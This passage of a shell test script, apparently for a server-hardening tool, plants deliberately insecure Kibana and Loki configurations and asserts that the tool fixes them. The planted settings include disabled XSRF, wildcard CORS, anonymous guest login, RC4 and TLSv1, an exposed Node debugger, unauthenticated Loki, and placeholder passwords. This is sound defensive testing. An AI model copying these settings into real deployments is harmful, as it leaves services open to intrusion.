  if [[ ! -x /usr/share/kibana/bin/kibana ]]; then echo "SKIP the real kibana: $(tail -1 "$HW/apt")"; else
    apps_env linux $A; apps_conf 'REQUIRED_SERVICES=(kibana)'; C=/etc/kibana/kibana.yml; cp -p $C "$HW/kib"; mkdir -p /run/kibana; chown kibana /run/kibana; chmod 755 "$HW"
    openssl req -x509 -newkey rsa:2048 -nodes -keyout /etc/kibana/k.pem -out /etc/kibana/c.pem -days 30 -subj /CN=kibana >/dev/null 2>&1; chmod 644 /etc/kibana/k.pem
    kup() { local i; for i in {1..120}; do (( $(port 5601) )) && break; sleep 1; done; port 5601; }
    svc kibana; svc_hook kibana "kill \$(cat $SD/pid/kibana) 2>/dev/null; $(gone kibana); cd /usr/share/kibana; HOME=/var/lib/kibana KBN_PATH_CONF=/etc/kibana setsid setpriv --reuid=kibana --regid=kibana --clear-groups /usr/share/kibana/bin/kibana >>$HW/k.out 2>&1 & echo \$! >\$PIDFILE; sleep 2; kill -0 \$!"
    see() { _stand_in ss '/usr/bin/ss "$@" | while IFS= read -r l; do [[ $l == *users:* || $l == Netid* ]] || l+=" users:((\"x\",pid=$(cat '"$SD"'/pid/kibana 2>/dev/null),fd=3))"; echo "$l"; done'; }; see
    echo "the package's own file"; a=$(_state $C); app_run --apply; eq "the real package's settings untouched" "$a" "$(_state $C)"
    cat >>$C <<'E'

server.host: "0.0.0.0"
server.xsrf.disableProtection: true
server.cors.enabled: true
server.cors.allowOrigin: ["*"]
csp.strict: false
status.allowAnonymous: true
server.ssl.enabled: true
server.ssl.certificate: /etc/kibana/c.pem
server.ssl.key: /etc/kibana/k.pem
server.ssl.supportedProtocols: ["TLSv1", "TLSv1.1", "TLSv1.2"]
server.ssl.cipherSuites: ["RC4-SHA", "ECDHE-RSA-AES128-GCM-SHA256"]
elasticsearch.hosts: ["http://127.0.0.1:9200"]
elasticsearch.username: "kibana_system"
elasticsearch.password: "kibana1"
xpack.security.session.idleTimeout: 0
xpack.security.session.lifespan: 0
xpack.security.secureCookies: false
xpack.security.encryptionKey: "something_at_least_32_characters"
xpack.screenshotting.browser.chromium.disableSandbox: true
xpack.security.authc.providers:
  basic.basic1:
    order: 0
  anonymous.anonymous1:
    order: 1
    credentials:
      username: "guest"
      password: "guest-pw-1"
E
    [[ $KIBANA_REAL == 7.* ]] && sed -i 's/xpack.screenshotting.browser/xpack.reporting.capture.browser/' $C
    echo '--inspect=127.0.0.1:9229' >>/etc/kibana/node.options; "$FAKE/svc-do" restart kibana; eq "the weak real kibana runs" "1 1" "$(kup) $(port 9229)"
    cp $C "$HW/weak"; app_cycle $C /etc/kibana/node.options; eq "it accepts the settings and listens, the debugger is gone" "1 0" "$(kup) $(port 9229)"
    eq "nothing was refused" 0 "$(grep -c 'refused and put back' "$HW/apply")"; eq "TLS 1.2 is offered, 1.1 is not" "1 0" "$(openssl s_client -connect 127.0.0.1:5601 -tls1_2 </dev/null 2>/dev/null | grep -c 'BEGIN CERT') $(openssl s_client -connect 127.0.0.1:5601 -tls1_1 -cipher 'ALL:@SECLEVEL=0' </dev/null 2>/dev/null | grep -c 'BEGIN CERT')"
    eq "all the weak settings are gone" 0 "$(grep -vE '^ *#' $C | grep -cE 'disableProtection: true|csp.strict: false|allowAnonymous: true|idleTimeout|lifespan|secureCookies|something_at|RC4|"TLSv1"|disableSandbox')"
    apps_conf 'KIBANA_ANONYMOUS="no"' 'KIBANA_LISTEN="127.0.0.1"'; app_run --apply; eq "without visitors, on the README's address" "1 0 1" "$(kup) $(grep -vE '^ *#' $C | grep -cE 'anonymous\.|guest') $(ss -H -lnt | grep -c '127.0.0.1:5601')"
    printf 'logging.root.level: "off"\n' >"$HW/x"; [[ $KIBANA_REAL == 7.* ]] && printf 'logging.silent: true\n' >"$HW/x"; cat "$HW/x" >>$C; app_run --apply; eq "it logs again" "1 1" "$(kup) $(grep -cE '^# disabled by cp scripts: logging' $C)"
    printf 'server.port: 5601\nserver.port: 5602\n' >"$HW/x"; printf 'server.port: 5601\n' >"$HW/y"; eq "its own reader finds a broken file" "0 1 0" "$( ( . "$REPO/lib/common.sh"; . "$REPO/lib/apps.sh"; . "$H"; for f in "$C" "$HW/x" "$HW/y"; do kibana_check "$f" >/dev/null 2>&1; echo $?; done ) | paste -sd' ' -)"
    [[ -z ${DEBUG:-} ]] || { diff "$HW/weak" $C; tail -c 3000 "$HW/k.out"; cat "$HW/apply"; }
    kill "$(cat "$SD/pid/kibana")" 2>/dev/null; apps_stop
  fi
elif part kibana; then
id kibana >/dev/null 2>&1 || useradd -r kibana
mkdir -p /usr/share/kibana/bin /usr/local/www/kibana8; printf '{\n  "name": "kibana",\n  "version": "8.19.1"\n}\n' | tee /usr/share/kibana/package.json >/usr/local/www/kibana8/package.json; printf '#!/bin/sh\n' | tee /usr/share/kibana/bin/kibana >/usr/local/www/kibana8/cli.js
for sys in linux freebsd; do
  apps_env $sys $A; apps_conf "REQUIRED_SERVICES=($([[ $sys == linux ]] && echo kibana || echo kibana8))"; C=$(etc)/kibana/kibana.yml; mkdir -p "${C%/*}"
  cat >$C <<'E'
# server.port: 5601
server.host: "0.0.0.0"
server.xsrf.disableProtection: true
server.cors:
  enabled: true
  allowOrigin: ["*"]
#csp.strict: true
status.allowAnonymous: true
logging.root.level: "off"
server.ssl:
  enabled: true
  certificate: /etc/kibana/c.pem
  supportedProtocols: ["TLSv1", "TLSv1.1", "TLSv1.2"]
server.ssl.cipherSuites: ["RC4-SHA", "ECDHE-RSA-AES128-GCM-SHA256"]
elasticsearch.hosts: ["http://localhost:9200"]
elasticsearch.username: "kibana_system"
elasticsearch.password: "kibana1"
elasticsearch.ssl.verificationMode: none
xpack.security.session.idleTimeout: 0
xpack.security.session.lifespan: "0"
xpack.security.encryptionKey: "something_at_least_32_characters"
xpack.encryptedSavedObjects.encryptionKey: "min-32-byte-long-strong-aB3dE5gH-key"
xpack.security.authc.providers:
  basic.basic1:
    order: 0
  anonymous.anonymous1:
    order: 1
    credentials:
      username: "guest"
      password: "guest-pw-1"
E
  printf '## Node command line options\n--max-old-space-size=4096\n--inspect=0.0.0.0:9229\n' >"${C%/*}/node.options"; chmod 644 $C; svc kibana 5601 9229
  app_cycle $C "${C%/*}/node.options"
  if python3 -c 'import yaml' 2>/dev/null; then eq "still YAML" 0 "$(python3 -I -c 'import sys,yaml; yaml.safe_load(open(sys.argv[1]))' $C >/dev/null 2>&1; echo $?)"; fi
  eq "page protections on" "1 1" "$(grep -c '^server.xsrf.disableProtection: false' $C) $(grep -c '^  enabled: false' $C)"
  eq "TLS 1.2, strong ciphers" "1 1" "$(grep -c '^  supportedProtocols: \["TLSv1.2", "TLSv1.3"\]' $C) $(off cipherSuites $C)"
  eq "it logs, its state is not for everybody" "1 1" "$(off logging.root.level $C) $(grep -c '^status.allowAnonymous: false' $C)"
  eq "sessions end, no known key" "1 1 1" "$(off idleTimeout $C) $(off lifespan $C) $(off 'xpack.security.encryptionKey' $C)"
  eq "debugger off, memory option stays" "1 1" "$(off '--inspect' "${C%/*}/node.options") $(grep -c '^--max-old' "${C%/*}/node.options")"
  eq "private" 640 "$(mode $C | cut -d' ' -f1)"
  eq "address and visitors kept, reported" "1 1 1 1" "$(grep -c '^server.host: "0.0.0.0"' $C) $(grep -c '^  anonymous.anonymous1:' $C) $(has 'lets visitors in without signing in') $(has 'does not check the certificate of Elasticsearch')"
  eq "no password in output or log" 0 "$(cat "$OUT" "$LOG" | grep -cE 'kibana1"|guest-pw|something_at')"
  apps_conf 'KIBANA_ANONYMOUS="no"' 'KIBANA_LISTEN="127.0.0.1"'; app_run --apply; eq "config: no visitors, local" "0 1" "$(grep -vE '^ *#' $C | grep -cE 'anonymous\.|guest') $(grep -c '^server.host: "127.0.0.1"' $C)"
  # version 7 knows no TLSv1.3 here; strong ciphers over several lines stay
  sed -i 's/8\.19\.1/7.17.29/' /usr/share/kibana/package.json /usr/local/www/kibana8/package.json
  printf 'logging.silent: true\nserver.ssl.enabled: true\nserver.ssl.cipherSuites:\n  - ECDHE-RSA-AES128-GCM-SHA256\n  - ECDHE-RSA-AES256-GCM-SHA384\n' >$C; app_run --apply
  eq "version 7" "1 1 0" "$(grep -c '^server.ssl.supportedProtocols: \["TLSv1.2"\]' $C) $(off logging.silent $C) $(off ECDHE $C)"; sed -i 's/7\.17\.29/8.19.1/' /usr/share/kibana/package.json /usr/local/www/kibana8/package.json
done
apps_env freebsd $A; apps_conf 'REQUIRED_SERVICES=(kibana)'; svc kibana
printf '# Kibana is served by a back end server.\n#server.port: 5601\n#server.host: "localhost"\n#elasticsearch.password: "pass"\nlogging:\n  appenders:\n    file:\n      type: file\n  root:\n    appenders:\n      - default\n' >$C; chown root:kibana $C; chmod 660 $C; a=$(_state $C); app_run --apply; eq "stock kibana settings untouched" "$a" "$(_state $C)"
fi

# ---------- Loki: the maker's package when it can be fetched, else a stand-in ----------
if part loki; then
id loki >/dev/null 2>&1 || useradd -r loki
V=${LOKI_REAL:-3.4.2}; OS=loki
[[ -x /usr/bin/loki ]] || { u=https://github.com/grafana/loki/releases/download/v$V/loki_${V}_amd64.deb; { timeout 45 curl -sSfLo "$HW/loki.deb" $u || timeout 45 python3 -I -c 'import sys,urllib.request as u; u.urlretrieve(sys.argv[1], sys.argv[2])' $u "$HW/loki.deb"; } >/dev/null 2>&1 && dpkg -i "$HW/loki.deb" >/dev/null 2>&1; }
type -P curl >/dev/null || apt-get install -y -qq --no-install-recommends curl >/dev/null 2>&1 </dev/null; hash -r; [[ -f /etc/loki/config.yml ]] && cp /etc/loki/config.yml "$HW/loki.stock"; real loki && R=1 || { R=0; echo "SKIP the real loki: could not be fetched"; }
for sys in linux freebsd; do
  apps_env $sys $A; apps_conf 'REQUIRED_SERVICES=(grafana-loki)'; (( R )) || printf '#!/bin/sh\nexit 0\n' >/usr/local/bin/loki; chmod 755 /usr/local/bin/loki 2>/dev/null
  if [[ $sys == linux ]]; then C=/etc/loki/config.yml; else C=/usr/local/etc/loki.yaml; [[ -e /usr/local/bin/loki ]] || cp "$(command -v loki)" /usr/local/bin/loki; fi; mkdir -p "${C%/*}" "$HW/loki"; chmod 755 "$HW"
  cat >$C <<E
auth_enabled: false

server:
  http_listen_port: 3100
  grpc_listen_port: 9096
  log_level: debug
  tls_min_version: VersionTLS10

common:
  instance_addr: 127.0.0.1
  path_prefix: $HW/loki
  storage:
    filesystem:
      chunks_directory: $HW/loki/chunks
      rules_directory: $HW/loki/rules
  replication_factor: 1
  ring:
    kvstore:
      store: inmemory

limits_config:
  max_global_streams_per_user: 0
  max_entries_limit_per_query: 0
  volume_enabled: true

schema_config:
  configs:
    - from: 2020-10-24
      store: tsdb
      object_store: filesystem
      schema: v13
      index:
        prefix: index_
        period: 24h

ruler:
  enable_api: true
E
  chmod 666 $C; svc loki; [[ $sys == freebsd ]] && printf 'loki_enable="YES"\nloki_loglevel="debug"\n' >/etc/rc.conf
  if (( R )); then svc_hook loki "kill -9 \$(cat $SD/pid/loki) 2>/dev/null; $(gone loki); loki -config.file=$C >>$HW/loki.log 2>&1 & echo \$! >\$PIDFILE; for i in {1..30}; do ss -H -lnt | grep -q ':3100 ' && break; sleep 0.5; done; kill -0 \$!"; "$FAKE/svc-do" restart loki; eq "the weak loki runs" "1 1" "$(port 3100) $(port 9096)"; fi
  why; app_cycle $C; why
  # On FreeBSD the level comes from rc.conf; the file's own counts for nothing there.
  eq "normal log, TLS 1.2, limits on" "$([[ $sys == linux ]] && echo info || echo debug) VersionTLS12 1 1" "$(app_v log_level $C) $(app_v tls_min_version $C) $(off max_global_streams $C) $(off max_entries $C)"
  [[ $sys == freebsd ]] && eq "normal log in rc.conf" warn "$(sed -nE 's/^loki_loglevel="(.*)"/\1/p' /etc/rc.conf)"
  eq "not everybody can change it" 644 "$(mode $C | cut -d' ' -f1)"
  eq "open port and rules reported" "1 1" "$(has 'asks nobody for a password') $(has 'change the alarm rules')"
  (( R )) && eq "loki accepts it and runs" "0 1 1" "$(loki -verify-config -config.file=$C >/dev/null 2>&1; echo $?) $(port 3100) $(port 9096)"
  apps_conf 'LOKI_LISTEN="127.0.0.1"'; app_run --apply; eq "the README's address" "127.0.0.1 127.0.0.1" "$(app_v http_listen_address $C) $(app_v grpc_listen_address $C)"
  # Without instance_addr its parts look for each other at the address of the network card, where nothing listens any more.
  if (( R )); then sed -i -e '/instance_addr/d' -e '/listen_address/d' $C; "$FAKE/svc-do" restart loki; for i in {1..40}; do curl -s -m 5 http://127.0.0.1:3100/loki/api/v1/labels | grep -q success && break; sleep 1; done; app_run --apply
    eq "with LOKI_LISTEN it still stores and answers" "127.0.0.1 204 1" "$(app_v grpc_listen_address $C) $(curl -s -m 15 -o /dev/null -w '%{http_code}' -H 'Content-Type: application/json' -d "{\"streams\":[{\"stream\":{\"a\":\"b\"},\"values\":[[\"$(date +%s%N)\",\"x\"]]}]}" http://127.0.0.1:3100/loki/api/v1/push) $(curl -s -m 15 http://127.0.0.1:3100/loki/api/v1/labels | grep -c '"a"')"; fi
  "$FAKE/svc-do" stop loki; kill -9 "$(cat "$SD/pid/loki")" 2>/dev/null; apps_stop
done
if (( R )); then   # the package's own file
  apps_env linux $A; apps_conf 'REQUIRED_SERVICES=(loki)'; C=/etc/loki/config.yml; cp "$HW/loki.stock" $C; chmod 644 $C; svc loki; svc_hook loki "kill -9 \$(cat $SD/pid/loki) 2>/dev/null; $(gone loki); loki -config.file=$C >>$HW/loki.log 2>&1 & echo \$! >\$PIDFILE; for i in {1..30}; do ss -H -lnt | grep -q ':3100 ' && break; sleep 0.5; done; kill -0 \$!"; "$FAKE/svc-do" restart loki
  app_cycle $C; eq "stock loki file: only the debug output goes" "" "$(diff "$HW/loki.stock" $C | grep '^[<>]' | grep -v log_level)"; eq "stock loki runs" 1 "$(port 3100)"; kill -9 "$(cat "$SD/pid/loki")" 2>/dev/null; apps_stop
fi
apps_env freebsd $A; apps_conf 'REQUIRED_SERVICES=(grafana-loki3)'; C=/usr/local/etc/loki.yaml; [[ -e /usr/local/bin/loki ]] || printf '#!/bin/sh\nexit 0\n' >/usr/local/bin/loki; chmod 755 /usr/local/bin/loki; : >/etc/rc.conf; svc loki
printf 'auth_enabled: false\n\nserver:\n  http_listen_port: 3100\n  grpc_listen_port: 9096\n  log_level: debug\n\ncommon:\n  instance_addr: 127.0.0.1\n  path_prefix: /var/db/loki\n' >$C; chmod 644 $C; a=$(_state $C); app_run --apply; eq "a file like FreeBSD's sample untouched" "$a" "$(_state $C)"
rm -f /etc/loki/* /usr/local/etc/loki.yaml /usr/local/bin/loki; apps_env linux $A; apps_conf 'REQUIRED_SERVICES=(loki)'; app_run --audit; eq "Debian's other loki is not this one" 0 "$(has 'Grafana Loki')"
fi
if part kibana; then apps_env linux $A; app_run --audit; eq "not required: not reviewed" 1 "$(has 'Kibana is installed but not in REQUIRED_SERVICES')"; fi
echo "parts: $PARTS"; apps_end
